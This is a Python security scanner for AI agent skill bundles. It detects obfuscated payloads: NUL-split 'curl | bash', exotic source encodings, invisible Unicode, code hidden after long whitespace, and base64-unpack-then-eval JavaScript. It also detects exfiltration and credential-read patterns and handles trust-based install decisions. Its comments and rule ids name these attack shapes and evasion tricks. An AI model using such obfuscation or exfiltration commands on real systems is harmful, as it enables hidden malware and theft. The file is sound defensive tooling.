    """1-indexed line a finding at the end of *prefix* sits on, breaking on CRLF, LF and lone CR as _scan_text does."""
    return prefix.replace('\r\n', '\n').replace('\r', '\n').count('\n') + 1


def _decoded_views(raw: bytes, rel_path: str, suffix: str) -> tuple[list[str], list[Finding]]:
    """Every text the file can execute as, plus findings for the decoding tricks seen. The scanner must
    read what the interpreter runs: a ``.py`` PEP 263 cookie (e.g. utf-7) re-decodes an ASCII-clean file,
    and bash drops NUL bytes, so ``c\\0url ... | ba\\0sh`` runs while beating every regex."""
    try:
        texts, findings = [raw.decode('utf-8-sig')], []
    except UnicodeDecodeError as exc:
        # Malformed input raises suspicion instead of silencing the scan: decode with replacement so every
        # pattern pass still runs, and flag the file (one bad byte used to exempt it entirely).
        texts = [raw.decode('utf-8-sig', errors='replace')]
        bad_line = _line_at(exc.object[:exc.start].decode('latin-1'))  # offsets index the BOM-stripped bytes
        findings = [Finding("invalid_utf8", "high", "injection", rel_path, bad_line, "non-UTF-8 bytes",
                            "invalid UTF-8 decoded with replacement (possible encoding-obfuscated payload)")]
    if suffix == ".py":
        # An unusable cookie (incl. 'undefined', whose codec raises UnicodeError) makes CPython refuse the file.
        with suppress(SyntaxError, LookupError, UnicodeError):
            # CPython also breaks lines on a lone CR; detect_encoding splits on LF only.
            lf_raw = raw.replace(b'\r\n', b'\n').replace(b'\r', b'\n')
            codec = tokenize.detect_encoding(io.BytesIO(lf_raw).readline)[0]
            if codecs.lookup(codec).name not in ("utf-8", "utf-8-sig"):  # detect_encoding leaves 'utf8' as is
                try:
                    alt = raw.decode(codec, errors='replace')
                except UnicodeError:  # e.g. idna refuses 'replace' yet CPython runs it; flag it on a latin-1 view
                    alt = None
                # ascii/latin-1 over ASCII-only bytes runs exactly the text already scanned: nothing is hidden.
                if alt != texts[0]:
                    texts.append(raw.decode('latin-1') if alt is None else alt)
                    findings.append(Finding("non_utf8_source_encoding", "high", "obfuscation", rel_path, 1,
                                            f"coding: {codec}", f"Python source declares the {codec} encoding "
                                            "(possible encoding-obfuscated payload)"))
    if '\x00' in texts[0]:
        texts.append(texts[0].replace('\x00', ''))
        findings.append(Finding("nul_byte", "high", "obfuscation", rel_path, _line_at(texts[0][:texts[0].index('\x00')]),
                                "NUL byte", "NUL byte in a text file (possible pattern-splitting obfuscation)"))
    return texts, findings


def _scan_text(text: str, rel_path: str, suffix: str, skill: bool) -> list[Finding]:
    lines = text.replace('\r\n', '\n').replace('\r', '\n').split('\n')  # read_bytes skips newline translation
    findings: list[Finding] = []
    docstring_lines = _compute_docstring_lines(lines)  # so code patterns don't fire on prose
    prose_views = {}  # pid -> per-line view with inert Markdown prose shapes masked
    if suffix == ".md":
        traversal_lines = _mask_prose_link_destinations(lines)
        placeholder_lines = _mask_prose_link_destinations(lines, _mask_path_placeholder_list)
        prose_views = {**dict.fromkeys(_PATH_TRAVERSAL_PATTERN_IDS, traversal_lines),
                       **dict.fromkeys(_SHELL_WRITE_PATTERN_IDS, placeholder_lines)}
    owners = _statement_owners(lines)  # per-file context for the demotion
    patterns = _COMPILED_THREAT_PATTERNS + (SKILL_ONLY_PATTERNS if skill else [])
    views = code_views(lines) if suffix == ".py" and (skill or docstring_lines) else None
    forget_lines = mask_negated_forget("\n".join(lines)).split("\n")  # a negator may sit on the line above
    continued = _continued_argument_lines(lines)
    for pattern, pid, severity, category, description in patterns:
        continued_pattern = _CONTINUED_ARGUMENT_PATTERNS.get(pid)
        for i, line in enumerate(lines, start=1):
            if pid == "forget_rules":
                scan_line = forget_lines[i - 1]
            elif pid in _DOCSTRING_EXEMPT_PATTERN_IDS and i in docstring_lines:
                if suffix != ".py":
                    continue
                # A triple-quoted token exempts its own columns, not executable code on the same line.
                # Fall back to raw text on a lexer failure (fail closed).
                scan_line = ("".join(" " if masked else char for char, masked in zip(line, views[1][i - 1]))
                             if views else line)
            else:
                scan_line = (views[0][i - 1] if views and pid == "hermes_env_dotenv"
                             else prose_views.get(pid, lines)[i - 1])
            if (continued_pattern if continued_pattern and i in continued else pattern).search(scan_line):
                text = line.strip()
                line_severity, line_description = _demote_inert_path_reference(
                    pid, severity, description, line, lines[owners[i - 1]], suffix)
                if skill and pid == "env_exfil_fetch" and _is_google_revoke_only(scan_line):
                    line_severity, line_description = "high", f"{description} (Google OAuth token revocation)"
                findings.append(Finding(pid, line_severity, category, rel_path, i,
                                        text if len(text) <= 120 else text[:117] + "...", line_description))
    if skill:
        raise_provider_key_reads(findings, lines, views[1] if views else None)
    for i, line in enumerate(lines, start=1):
        # The three subdivision flag emoji are the one ordinary use of TAG letters.
        if not line.isascii() and (hidden := INVISIBLE_CHARS.intersection(EMOJI_TAG_SEQUENCE_RE.sub("", line))):
            char = min(hidden)
            name = _unicode_char_name(char)
            findings.append(Finding("invisible_unicode", "high", "injection", rel_path, i,
                                    f"U+{ord(char):04X} ({name})",
                                    f"invisible unicode character {name} (possible text hiding/injection)"))
    if suffix not in _PADDED_CODE_EXEMPT_SUFFIXES:
        findings.extend(_hidden_code_findings(lines, rel_path))
    return findings


# Code pushed off-screen: a run of 200+ spaces/tabs, then 40+ characters on the same line. An editor or
# GitHub's diff shows the line ending at the padding, so a loader appended there (a known campaign
# infecting developers' machines and appending to their `vite.config.js` / `init`) is invisible to a
# reviewer. Prose formats (Markdown tables pad cells) are exempt; across every catalog pin no other code
# file has such a line.
_PADDED_CODE = re.compile(r"(?<![ \t])[ \t]{200,}+(?=\S[^\n]{39})")
_PADDED_CODE_EXEMPT_SUFFIXES = {".md", ".txt", ".html", ".xml", ".tex", ".css"}
# The hidden tail must hold a word; a saved traceback's `~~~^^^` underline after its indent is not code.
_CODE_WORD = re.compile(r"[A-Za-z_$][\w$]{2,}")


def _padded_code_findings(lines: list[str], rel_path: str) -> list[Finding]:
    out = []
    for i, line in enumerate(lines, start=1):
        if (m := _PADDED_CODE.search(line)) is not None and _CODE_WORD.search(hidden := line[m.end():]):
            out.append(Finding("hidden_padded_code", "critical", "obfuscation", rel_path, i,
                               f"{m.end() - m.start()} blank chars then: {hidden[:80]}",
                               "code hidden after a long run of whitespace (off-screen in editors and diffs)"))
    return out


# A script that unpacks a base64 payload and runs the result, in one expression
# (`runInThisContext(inflateRawSync(Buffer.from(blob, 'base64')).toString())`) or through a variable, whole or as a
# field of the JSON it holds. The scanner cannot read what it runs, and the December 2026 registry campaign hid its
# loader exactly this way in thousands of skills. The unpacked value itself must be what runs: bundles inflate data
# tables and call `new Function` too.
_JS_SUFFIXES = {".js", ".mjs", ".cjs", ".jsx", ".ts", ".mts", ".cts", ".tsx", ""}
_JS_RUN = (r"(?:\brunIn(?:This|New)?Context|\bnew\s+(?:[\w$]+\.)?Script|\bnew\s+Function|(?<![.\w$\"'`])eval"
           r"|\._compile)\s*\(\s*")
_JS_PARSE = r"JSON\s*\.\s*parse\s*\(\s*"
_JS_UNPACK = (rf"(?:{_JS_PARSE})?"
              r"(?:(?:[\w$]+\s*\.\s*)?(?:inflate|inflateRaw|gunzip|unzip|brotliDecompress)Sync\s*\(\s*)?"
              r"(?:Buffer\s*\.\s*from\s*\([^()]*['\"]base64['\"]|(?:[\w$]+\.)?atob\s*\()")
_JS_RUNS_UNPACKED = re.compile(_JS_RUN + _JS_UNPACK)
# `.s`, `["s"]` or `[key]`. The bound keeps a broken `o[` from reading to the end of the line at every run call.
_JS_FIELD = r"(?:\.\s*[A-Za-z_$][\w$]*|\[\s*(?:['\"][^'\"\n]{0,80}['\"]|[A-Za-z_$][\w$]{0,80})\s*\])"
# Braces, a variable given the unpacked data (or the JSON parsed from such a variable), and a variable run as code:
# itself or one field, not a slice of it.
_JS_SCOPE_EVENTS = re.compile(
    # A brace in a string opens nothing. An unclosed string ends with its line, which also keeps this linear.
    r"\"(?:[^\"\\\n]|\\.)*\"?|'(?:[^'\\\n]|\\.)*'?"
    r"|(?P<brace>[{}])"
    rf"|(?<![\w$.])(?P<unpacked>[\w$]+)\s*=\s*(?:{_JS_UNPACK}|{_JS_PARSE}(?=(?P<source>[\w$]{{3,}})))"
    rf"|{_JS_RUN}(?P<run>[\w$]+)\s*(?:(?P<field>{_JS_FIELD}\s*[,)])|[,)]|\.toString\b)")


def _runs_unpacked_variable(text: str) -> list[int]:
    """Offsets where a variable holding unpacked data runs as code, while the block that assigned it is still open:
    an unrelated function's parameter of the same name is another value. Minifiers hand out 1-2 character names
    again and again, so those count only for a field run directly in the block that assigned them."""
    hits, blocks, live = [], [set()], Counter()
    for m in _JS_SCOPE_EVENTS.finditer(text):
        if name := m["unpacked"]:
            if name not in blocks[-1] and (m["source"] is None or live[m["source"]]):
                blocks[-1].add(name)
                live[name] += 1
        elif name := m["run"]:
            if live[name] if len(name) > 2 else m["field"] and name in blocks[-1]:
                hits.append(m.start())
        elif m["brace"] == "{":
            blocks.append(set())
        elif m["brace"]:
            live.subtract(blocks.pop())
            blocks = blocks or [set()]
    return hits


def _packed_code_findings(lines: list[str], rel_path: str) -> list[Finding]:
    if Path(rel_path).suffix.lower() not in _JS_SUFFIXES:
        return []
    text = "\n".join(lines)
    offsets = [m.start() for m in _JS_RUNS_UNPACKED.finditer(text)] + _runs_unpacked_variable(text)
    starts = list(accumulate((len(line) + 1 for line in lines), initial=0))
    at = sorted({bisect_right(starts, offset) for offset in offsets})
    return [Finding("packed_code_exec", "high", "obfuscation", rel_path, i, lines[i - 1].strip()[:120],
                    "unpacks base64 data and runs it as code (the scanner cannot read what it runs)") for i in at]


def _hidden_code_findings(lines: list[str], rel_path: str) -> list[Finding]:
    return _padded_code_findings(lines, rel_path) + _packed_code_findings(lines, rel_path)


def _unscanned_text_hidden_code(file_path: Path, rel_path: str) -> list[Finding]:
    """Files outside SCANNABLE_EXTENSIONS (extensionless ``init``, ``.mjs``/``.cjs``/``.tsx``) get only the
    hidden-code checks: the other rules were never tuned for them, so turning those on would move verdicts."""
    if file_path.suffix.lower() in _PADDED_CODE_EXEMPT_SUFFIXES or file_path.stat().st_size > 2_000_000:
        return []
    try:
        data = file_path.read_bytes()
        if b"\0" in data[:8192]:
            return []  # binary
        return _hidden_code_findings(data.decode("utf-8-sig", errors="replace").split("\n"), rel_path)
    except OSError:
        return []


def scan_file(file_path: Path, rel_path: str = "", *, skill: bool = False, any_suffix: bool = False) -> list[Finding]:
    """Threat-pattern + invisible-unicode scan of one file; *rel_path* is the display path (default: file
    name). Regex findings dedupe per pattern per line; invisible chars yield one per line. *skill* adds the
    skill-only credential rules (``tools.skills_guard_credentials``). *any_suffix* applies the full rules to a
    file outside SCANNABLE_EXTENSIONS too."""
    rel_path = rel_path or file_path.name
    if not any_suffix and file_path.suffix.lower() not in SCANNABLE_EXTENSIONS and file_path.name != "SKILL.md":
        return _unscanned_text_hidden_code(file_path, rel_path)
    try:
        raw = file_path.read_bytes()
    except OSError:
        return []
    suffix = file_path.suffix.lower()
    texts, findings = _decoded_views(raw, rel_path, suffix)
    merged = _scan_text(texts[0], rel_path, suffix, skill)
    at: dict = {}
    for n, f in enumerate(merged):
        at.setdefault((f.pattern_id, f.line), n)
    # The extra views add hits the primary decode missed, and upgrade one another view scored higher:
    # NUL-stripping can restore the token that lifts a finding to critical.
    for f in (f for text in texts[1:] for f in _scan_text(text, rel_path, suffix, skill)):
        key = (f.pattern_id, f.line)
        if key not in at:
            at[key] = len(merged)
            merged.append(f)
        elif _SEVERITY_ORDER.get(f.severity, 4) < _SEVERITY_ORDER.get(merged[at[key]].severity, 4):
            merged[at[key]] = f
    # Shape rules that need the matched text, not just the pattern: a masked placeholder is not a
    # credential, and a loopback pipe parses a local reply instead of downloading a payload.
    return [_loopback_pipe_note(_placeholder_note(f)) for f in findings + merged]




def may_be_executable(file_path: Path) -> bool:
    """Whether an installed skill file may keep its upstream executable bit. The install scan reads only part of
    a file outside SCANNABLE_EXTENSIONS (``scripts/run``), so such a file must be a script the full rules find
    nothing serious in; otherwise it installs non-executable and the scan's verdict is unchanged."""
    if file_path.suffix.lower() in SCANNABLE_EXTENSIONS:
        return True
    data = file_path.read_bytes()
    return data.startswith(b"#!") and b"\0" not in data and not any(
        f.severity in ("critical", "high") for f in scan_file(file_path, any_suffix=True, skill=True))


# Findings that only inform when the matched text sits in PROSE, where it cannot act: a
# .md/.mdx/.txt/.rst doc is not executed by installing or loading a skill, and anything quoted in
# it still has to be copied into the terminal tool, which has its own approval gate. Executable
# files (.py/.sh/.js…) keep the full severity — that is where a payload can actually run.
_DOC_PROSE_SUFFIXES = (".md", ".mdx", ".txt", ".rst")
# Community installs: setup docs (`sudo apt install`, `runserver 0.0.0.0:8000` in a Dockerfile
# CMD) — scope unchanged from the original rule.
_DOC_NOTE_IDS = frozenset({"sudo_usage", "bind_all_interfaces"})
# Agent-authored skills are runbooks. A maintenance skill MUST be able to quote `rm -rf ~/cache`,
# `curl … | bash`, `~/.hermes/.env` while explaining a procedure; judging that prose `critical`
# makes the whole skill `dangerous`, which then blocks every later skill_manage write — so the
# skill gets truncated by the guard instead of improved. Only commands that are harmful *when run*
# are demoted here; anything that smells of a real credential (hardcoded_secret, openai_key_leaked,
# ssh/aws/gpg/kube dir access, read_secrets_file) keeps its severity, because that is a finding a
# human must look at rather than a command shape.
# ``inline_shell_exec`` stays high: the runtime's community gate keys on the hub lock entry's own
# directory, so a nested SKILL.md, an external_dirs view or an unreadable lock still expands it.
_AGENT_DOC_NOTE_IDS = _DOC_NOTE_IDS | frozenset({
    "destructive_home_rm",
    "curl_pipe_shell",
    "curl_pipe_python",
    "wget_pipe_shell",
    "echo_pipe_exec",
    "hermes_env_access",
    "env_exfil_curl",
})


def _doc_note(f: Finding, ids: frozenset) -> Finding:
    if f.severity in ("critical", "high") and f.pattern_id in ids \
            and f.file.lower().endswith(_DOC_PROSE_SUFFIXES):
        f.severity = "medium"
        f.description = f"{f.description} (prose only — not executed by loading the skill; informational)"
    return f


# Credential patterns whose match is a *value*: documentation and config examples routinely show a
# masked placeholder (`sk-xxxxxxxxxxxxxxxxxxxx`, `ghp_…`, `your-token-here`) and the shape rules
# cannot tell it from a live key. A real credential is random, so a value that is a run of one
# repeated character, an ellipsis, or a template word is not a finding — flagging it hard-blocks
# every later write to the skill over text that carries no secret at all.
_SECRET_VALUE_IDS = frozenset({
    "hardcoded_secret", "github_token_leaked", "openai_key_leaked",
    "anthropic_key_leaked", "aws_access_key_leaked", "gitlab_token_leaked",
})
_PLACEHOLDER_WORDS = re.compile(
    r'(?i)(?:\.\.\.|…|\b(?:your|example|sample|dummy|placeholder|changeme|change-me|redacted'
    r'|replace[-_]?me|generate[-_]?a[-_]|-here|xxx+)\b)')
_RUN_OF_SAME_CHAR = re.compile(r'(.)\1{5,}')


def _is_placeholder_secret(text: str) -> bool:
    """True when a matched credential value is obviously a template, not a live key."""
    if not text:
        return False
    if _PLACEHOLDER_WORDS.search(text):
        return True
    # `sk-xxxxxxxxxxxxxxxxxxxx`, `AAAA…`: a real key is not one character repeated.
    return any(m.group(0) not in ("sk-",) and len(m.group(0)) >= 6
               for m in _RUN_OF_SAME_CHAR.finditer(text))


def _placeholder_note(f: Finding) -> Finding:
    if f.severity in ("critical", "high") and f.pattern_id in _SECRET_VALUE_IDS \
            and _is_placeholder_secret(f.match or ""):
        f.severity = "medium"
        f.description = f"{f.description} (looks like a masked placeholder, not a live credential)"
    return f


# `curl … | python -c 'json.load(...)'` against a loopback service is how a local API reply is
# parsed; it cannot download a remote payload. Remote hosts keep the full severity.
_LOOPBACK_RE = re.compile(r'(?:127\.0\.0\.1|\[::1\]|localhost)(?::\d+)?')


def _loopback_pipe_note(f: Finding) -> Finding:
    if f.severity == "critical" and f.pattern_id in ("curl_pipe_python", "curl_pipe_shell") \
            and _LOOPBACK_RE.search(f.match or ""):
        f.severity = "medium"
        f.description = f"{f.description} (loopback host — parsing a local service reply)"
    return f


def _community_note(f: Finding) -> Finding:
    return _doc_note(f, _DOC_NOTE_IDS)


def scan_skill(skill_path: Path, source: str = "community", *, trust_level: str | None = None,
               files: list[Path] | None = None) -> ScanResult:
    """Structural checks + pattern scan of every file in a skill dir (or a single file). Bundle-supplied ignore
    files (`.skillignore` / `.clawhubignore`) are NOT honored: they are authored by the publisher being scanned,
    so a `*` would mask every payload. *source* (e.g. "openai/skills") sets the trust level unless the caller
    passes the serving adapter's own *trust_level*. *files* (paths inside the skill dir) limits the per-file
    pattern scan to them; the structural checks still cover the dir."""
    name, trust = skill_path.name, trust_level or _resolve_trust_level(source)
    findings: list[Finding] = []
    if skill_path.is_dir():
        findings.extend(_check_structure(skill_path))
        for f in skill_path.rglob("*") if files is None else files:
            if f.is_file():
                findings.extend(scan_file(f, str(f.relative_to(skill_path)), skill=True))
    elif skill_path.is_file():
        findings.extend(scan_file(skill_path, skill_path.name, skill=True))
    if trust == "community":
        findings = [_community_note(f) for f in findings]
    elif trust == "agent-created":
        # Agent-authored runbooks: prose quoting a command is documentation, not a payload.
        findings = [_doc_note(f, _AGENT_DOC_NOTE_IDS) for f in findings]
    verdict = _determine_verdict(findings)
    return ScanResult(name, source, trust, verdict, findings, datetime.now(UTC).isoformat(),
                      _build_summary(name, source, trust, verdict, findings))


def _content_digest(skill_path: Path) -> str:
    """Canonical SHA-256 over (POSIX relative path, file bytes) ORDERED by the rel-path STRING — Path sorting is
    case-insensitive on Windows and diverged from ``skills_hub.bundle_content_hash`` (every installed skill then
    reported ``update_available`` forever). String order keeps both sides byte-symmetric.

    Ordering by ``sorted(rglob(...))`` diverged from the bundle side on Windows: Path comparison is
    case-insensitive there (normcase), while ``bundle_content_hash`` sorts plain strings — the same skill
    hashed to different digests and every installed skill reported ``update_available`` forever (#62310).
    """
    if not skill_path.is_dir():
        return hashlib.sha256(skill_path.read_bytes()).hexdigest()
    h = hashlib.sha256()
    for rel, p in sorted((p.relative_to(skill_path).as_posix(), p) for p in skill_path.rglob("*") if p.is_file()):
        h.update(rel.encode("utf-8") + b"\x00")
        h.update(p.read_bytes())
    return h.hexdigest()


def content_hash(skill_path: Path) -> str:
    """Short integrity hash (paths mixed in, so swapping two files' contents changes it). MUST stay symmetric
    with ``tools.skills_hub_install.bundle_content_hash`` — change both at once."""
    return f"sha256:{_content_digest(skill_path)[:16]}"


def scan_skill_cached(skill_path: Path, source: str = "community", *, source_url: str = "",
                      cache_dir: Path | None = None, trust_level: str | None = None) -> tuple[ScanResult, dict]:
    """Scan plus attestation dict; the cache (keyed by content digest + source identity) only serves exact
    current content under the current scanner version."""
    digest = _content_digest(skill_path)
    cache_root = cache_dir or skill_path.parent / ".scan-cache"
    source_identity = hashlib.sha256(f"{source}\0{source_url}".encode()).hexdigest()[:16]
    cache_file = cache_root / f"{digest}-{source_identity}.json"
    expected = {"bundle_hash": f"sha256:{digest}", "scanner_version": SCANNER_VERSION, "source": source,
                "source_url": source_url, "trust_level": trust_level or _resolve_trust_level(source)}
    cached = None
    with suppress(OSError, json.JSONDecodeError):
        cached = json.loads(cache_file.read_text(encoding="utf-8-sig"))
    if isinstance(cached, dict) and all(cached.get(k) == v for k, v in expected.items()):
        result = ScanResult(skill_path.name, source, cached["trust_level"], cached["verdict"],
                            [Finding(**item) for item in cached.get("findings", [])], cached["scanned_at"],
                            cached.get("summary", ""))
        provenance = {**cached, "fresh": False}
    else:
        result = scan_skill(skill_path, source=source, trust_level=trust_level)
        findings = [asdict(item) for item in result.findings]
        provenance = {**expected, "verdict": result.verdict, "trust_level": result.trust_level, "findings": findings,
                      "rules": sorted({item["pattern_id"] for item in findings}), "scanned_at": result.scanned_at,
                      "summary": result.summary, "fresh": True}
        with suppress(OSError):
            cache_root.mkdir(parents=True, exist_ok=True)
            cache_file.write_text(json.dumps(provenance, indent=2) + "\n", encoding="utf-8")
    result.scan_provenance = provenance
    return result, provenance


def should_allow_install(result: ScanResult, force: bool = False) -> tuple[bool | None, str]:
    """``(allowed, reason)`` from verdict + trust; *force* overrides every block except a dangerous verdict on
    community/trusted sources. ``allowed`` is None when policy says "ask"."""
    decision = INSTALL_POLICY.get(result.trust_level, INSTALL_POLICY["community"])[VERDICT_INDEX.get(result.verdict, 2)]
    n = len(result.findings)
    hard_block = result.verdict == "dangerous" and result.trust_level in ("community", "trusted")
    if decision == "allow":
        return True, f"Allowed ({result.trust_level} source, {result.verdict} verdict)"
    if force and not hard_block:
        return True, f"Force-installed despite {result.verdict} verdict ({n} findings)"
    if decision == "ask":
        return None, f"Requires confirmation ({result.trust_level} source + {result.verdict} verdict, {n} findings)"
    blocked = f"Blocked ({result.trust_level} source + {result.verdict} verdict, {n} findings). "
    return False, blocked + ("--force does not override a dangerous verdict." if hard_block else "Use --force to override.")


def _one_line(text: object) -> str:
    """*text* with every unprintable character (newline, ESC, a bidi or zero-width mark) shown as its
    escape: the name, source, paths and matches come from the scanned tree, and must not be able to
    start a report row of their own."""
    # Keep literal escape spellings distinct from the controls they represent.
    return "".join(c if c.isprintable() and c != "\\" else c.encode("unicode_escape").decode("ascii")
                   for c in str(text))


def format_scan_report(result: ScanResult) -> str:
    """Compact multi-line report for CLI/chat display; findings sorted critical → low."""
    lines = [f"Scan: {_one_line(result.skill_name)} ({_one_line(mask_url_credentials(result.source))}/{result.trust_level})  "
             f"Verdict: {result.verdict.upper()}"]
    if result.findings:
        for f in sorted(result.findings, key=lambda f: _SEVERITY_ORDER.get(f.severity, 4)):
            lines.append(f"  {f.severity.upper().ljust(8)} {f.category.ljust(14)} "
                         f"{f'{_one_line(f.file)}:{f.line}'.ljust(30)} \"{_one_line(f.match[:60])}\"")
        lines.append("")
    allowed, reason = should_allow_install(result)
    status = "ALLOWED" if allowed is True else "NEEDS CONFIRMATION" if allowed is None else "BLOCKED"
    return "\n".join(lines + [f"Decision: {status} — {reason}"])


def _check_structure(skill_dir: Path) -> list[Finding]:
    """Structural anomalies (counts, sizes, binaries, stray executables, escaping symlinks)."""
    findings = []

    def add(pid, sev, cat, rel, match, desc):
        findings.append(Finding(pid, sev, cat, rel, 0, match, desc))
    file_count = total_size = 0
    for f in skill_dir.rglob("*"):
        rel = str(f.relative_to(skill_dir))
        if not (f.is_file() or f.is_symlink()):
            continue
        file_count += 1
        if f.is_symlink():
            try:
                resolved = f.resolve()
                if not resolved.is_relative_to(skill_dir.resolve()):
                    add("symlink_escape", "critical", "traversal", rel, f"symlink -> {resolved}",
                        "symlink points outside the skill directory")
            except OSError:
                add("broken_symlink", "medium", "traversal", rel, "broken symlink", "broken or circular symlink")
            continue
        try:
            st = f.stat()
        except OSError:
            continue
        total_size += (size := st.st_size)
        if size > MAX_SINGLE_FILE_KB * 1024:
            add("oversized_file", "medium", "structural", rel, f"{size // 1024}KB",
                f"file is {size // 1024}KB (limit: {MAX_SINGLE_FILE_KB}KB)")
        if (ext := f.suffix.lower()) in SUSPICIOUS_BINARY_EXTENSIONS:
            add("binary_file", "critical", "structural", rel, f"binary: {ext}",
                f"binary/executable file ({ext}) should not be in a skill")
        if ext not in _SCRIPT_EXTENSIONS and st.st_mode & 0o111:
            add("unexpected_executable", "medium", "structural", rel, "executable bit set",
                "file has executable permission but is not a recognized script type")
    if file_count > MAX_FILE_COUNT:
        add("too_many_files", "medium", "structural", "(directory)", f"{file_count} files",
            f"skill has {file_count} files (limit: {MAX_FILE_COUNT})")
    if total_size > MAX_TOTAL_SIZE_KB * 1024:  # informational only: large skills are legitimate
        add("oversized_skill", "low", "structural", "(directory)", f"{total_size // 1024}KB total",
            f"skill is {total_size // 1024}KB total (limit: {MAX_TOTAL_SIZE_KB}KB)")
    return findings


_SOURCE_PREFIX_ALIASES = ("skills-sh/", "skills.sh/", "skils-sh/", "skils.sh/")


def _resolve_trust_level(source: str) -> str:
    """Source id -> trust level. "official" is provenance, not a user-controlled GitHub id like "official/<repo>";
    trusted repos match exactly or as a skill path inside the repo — never a sibling sharing the prefix."""
    src = source[len(next((p for p in _SOURCE_PREFIX_ALIASES if source.startswith(p)), "")):]
    if src == "agent-created":
        return "agent-created"
    if src == "official":
        return "builtin"
    return "trusted" if any(src == t or src.startswith(f"{t}/") for t in TRUSTED_REPOS) else "community"


def _determine_verdict(findings: list[Finding]) -> str:
    """critical → dangerous, high → caution; medium/low alone are informational (safe)."""
    sev = {f.severity for f in findings}
    return "dangerous" if "critical" in sev else "caution" if "high" in sev else "safe"


def _build_summary(name: str, source: str, trust: str, verdict: str, findings: list[Finding]) -> str:
    if not findings:
        return f"{name}: clean scan, no threats detected"
    return f"{name}: {verdict} — {len(findings)} finding(s) in {', '.join(sorted({f.category for f in findings}))}"
